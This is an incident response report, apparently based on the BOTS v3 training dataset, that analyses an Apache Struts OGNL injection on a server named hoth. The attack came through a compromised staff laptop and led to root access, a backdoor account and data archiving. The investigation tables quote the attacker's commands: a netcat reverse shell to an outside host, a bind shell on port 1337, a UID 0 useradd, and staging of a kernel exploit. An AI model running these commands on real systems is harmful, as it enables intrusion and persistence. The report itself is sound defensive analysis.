# IR-002: Apache Struts RCE: Full Attack Chain (CVE-2017-9791, likely)

| Field | Detail |
|-------|--------|
| **Incident ID** | IR-002 |
| **Date** | 2018-08-20 |
| **Severity** | Critical |
| **Status** | Closed |
| **MITRE ATT&CK** | T1190, T1059.004, T1136.001, T1068, T1105, T1095 |
| **CVE** | CVE-2017-9791 (S2-048, Struts 1 plugin). Likely, not named in any log |
| **Analyst** | Atharva Acharya |
| **Dataset** | BOTS v3 (index=botsv3) |

> **Corrected December 2026.** The first version named CVE-2017-9805, treated 192.168.8.103 as the attacker's own address and listed times one hour late. A recheck of the logs showed a likely CVE-2017-9791 exploit from a compromised staff laptop, then root access.

All times are UTC. A second clock in the `hoth` logs shows the dataset was joined from separate recordings. The attack (11:05 to 11:49) sits in one unbroken segment, so its order is sound.

---

## 1. Executive Summary

On 2018-08-20 an attacker ran commands through an Apache Struts application on `hoth` (`192.168.9.30:8080`). The requests came from `192.168.8.103`, the VPN address of the staff laptop FYODOR-L, which was already controlled from `45.77.53.176`. The attacker gained root, created a UID 0 account, opened a reverse shell to `45.77.53.176:8088` and a root listener on port 1337, and packed files into an archive that FYODOR-L downloaded.

---

## 2. Detection

**Initial Alert:** SPL Rule 02

```spl
index=botsv3 sourcetype="stream:http"
| where match(form_data, "(?i)(ognl|OgnlContext|ProcessBuilder|Runtime\.exec|cmd=)")
| stats count by src_ip, dest_ip, uri_path
| sort -count
| table src_ip, dest_ip, uri_path, count
```

The alert fired on OGNL expressions in POSTs to `/frothlyinventory/integration/saveGangster.action` on `192.168.9.30`.

**Why CVE-2017-9791 is likely:** the request is a normal form post with OGNL in the `name` field. NVD describes CVE-2017-9791 as a malicious field value passed to ActionMessage in the Struts 1 plugin. CVE-2017-9805 is XML deserialisation in the REST plugin, and there is no XML here.

---

## 3. Investigation

### 3.1 Where the Requests Came From

| Time (UTC) | Event |
|------------|-------|
| 09:48:17 | Phishing email sent from `45.77.53.176` to staff, including fyodor |
| 10:01:41 | FYODOR-L runs a malicious shortcut (`.lnk`); traffic to `45.77.53.176:443` from 10:01:46 |
| 10:28:37 | VPN gives `192.168.8.103` to user fyodor |
| 10:47:06 | FYODOR-L fetches `/images/logos.png` (about 5.5 MB) from `45.77.53.176:3333`; `iexeplorer.exe` appears at 10:47:41 |
| 11:05:40 | `iexeplorer.exe` on FYODOR-L is launched with `whoami`, seconds before the same command reaches `hoth` |

FYODOR-L is a victim's machine used as the launch point. Reconnaissance seen: `hdoor.exe` on FYODOR-L scanned `192.168.9.1` to `192.168.9.50` at 10:43:10.

### 3.2 Commands Sent Through Struts

```spl
index=botsv3 sourcetype=stream:http dest_ip=192.168.9.30 dest_port=8080 src_ip=192.168.8.103
| eval c=substr(mvindex(split(_raw,"#cmd="),1),1,90)
| table _time status c
| sort _time
```

| Time (UTC) | Command |
|------------|---------|
| 11:05:43 | `whoami` |
| 11:06:02 | `id` |
| 11:06:20 | `groups` |
| 11:06:39 | `cat /etc/passwd` |
| 11:07:04 | `useradd -ou 0 -g 0 -M -N -r -s /bin/bash tomcat7 -p davidverve.com` |
| 11:07:28 | `uname -a` |
| 11:07:47 | `lsb_release -a` |
| 11:08:37 | `echo [base64] >> /tmp/colonel` |
| 11:09:50 | Second base64 blob |
| 11:10:14 | `ls -lf /tmp` |
| 11:10:56 | `base64 --decode /tmp/colonel > /tmp/colonel.c` |
| 11:11:27 | `cat /tmp/colonel.c` |
| 11:11:47 | `md5sum /tmp/colonel.c` |
| 11:12:53 | `mknod /tmp/backpipe` |
| 11:13:57 | `/bin/sh 0</tmp/backpipe \| nc 45.77.53.176 8088 1>/tmp/backpipe` |
| 11:33:47 | `mknod /tmp/backpipe` |
| 11:34:01 | Same reverse shell command |

The second blob starts with a JPEG picture header and no execution of the `.sh` file was seen, so it is likely not the root step.

### 3.3 Root Access

- **The first `useradd` likely failed.** It ran as uid 111 and no "new user" entry followed.
- **11:14:22:** `gcc colonel.c -o colonelnew` on the server.
- **11:16:58:** `./colonelnew` runs as uid 111. The next process IDs are `sh` and `/bin/bash` as uid 0.
- **11:24:44:** `auth.log` records `new user: name=tomcat7, UID=0`, created by root with a different password.

The decoded file describes itself as an Ubuntu 16.04.4 kernel privilege escalation. Which kernel CVE it uses is unknown.

### 3.4 Command and Control

```spl
index=botsv3 45.77.53.176
| eval port=coalesce(dest_port,DestinationPort,"-")
| stats count min(_time) as first max(_time) as last by sourcetype host port
| sort first
| convert ctime(first) ctime(last)
```

The reverse shell to `45.77.53.176:8088` is seen in `stream:http` (the command) and the firewall logs. It is raw netcat traffic through a named pipe, not HTTP.

---

## 4. Timeline

osquery times run 2 to 15 seconds behind web requests.

| Time (UTC) | Event |
|------------|-------|
| 11:17:29 to 11:23:42 | Root commands: account checks and searches for files |
| 11:24:00 | `cat /tmp/loot.txt` |
| 11:26:20 to 11:26:28 | `netcat-traditional` installed |
| 11:27:30 | Root listener: `netcat -v -l -p 1337 -e /bin/bash` |
| 11:34:48 | `./colonelnew` run again; second root shell |
| 11:38:58 | `/tmp/suitecrm.sql` created |
| 11:41:28 | `tar czvf blargh.tgz suitecrm.sql loot.txt` |
| 11:41:51 | Archive moved to the SuiteCRM web folder |
| 11:44:38 | FYODOR-L downloads `blargh.tgz` (HTTP 200, 739 bytes) |
| 11:48:22 to 11:48:39 | `.bash_history` and two macOS log paths deleted |

---

## 5. Findings

Struts was exploited from a compromised laptop, root was gained, and files were archived and downloaded to that laptop.

### Limits

- No log names the Struts CVE or the kernel CVE.
- Whether anyone connected to port 1337 is unknown.
- No proof was found that `blargh.tgz` left FYODOR-L for the internet. It is small (`suitecrm.sql` was logged at 0 bytes). The attacker later claimed by email to have company data; the route is unknown.
- Root commands after 11:34 are tied to the attacker by timing and content, not by session. An administrator (klagerfield) also had root shells open.
- `tomcat7` appears in a 10:24:58 account listing. This is likely left from an earlier run on the original recording (not proven).

---

## 6. MITRE ATT&CK Mapping

| Technique | ID | Detail |
|-----------|----|--------|
| Exploit Public-Facing Application | T1190 | Struts OGNL injection (CVE-2017-9791, likely) |
| Unix Shell | T1059.004 | OS commands run through OGNL expressions |
| Create Local Account | T1136.001 | `tomcat7` account (UID 0) |
| Exploitation for Privilege Escalation | T1068 | Local kernel exploit (`colonel.c`) |
| Ingress Tool Transfer | T1105 | Base64 exploit source sent by POST |
| Non-Application Layer Protocol | T1095 | netcat reverse shell on port 8088 |

---

## 7. Recommendations

1. Patch Struts against CVE-2017-9791 and remove the Showcase app
2. Block OGNL syntax in POST bodies at a WAF (not tested)
3. Isolate and rebuild `hoth` and FYODOR-L; reset fyodor's passwords and VPN access
4. Remove `tomcat7` and rotate credentials held on `hoth`
5. Block `45.77.53.176` and search for other hosts contacting it
6. Restrict outbound traffic from application servers

---

## 8. Artifacts

| Type | Value |
|------|-------|
| Source of requests | 192.168.8.103 (FYODOR-L, compromised host) |
| Target | 192.168.9.30:8080 (`hoth`) |
| Attacker infrastructure | 45.77.53.176 (ports 443, 3333, 8088) |
| Related incident | IR-001 (web scanning review) |
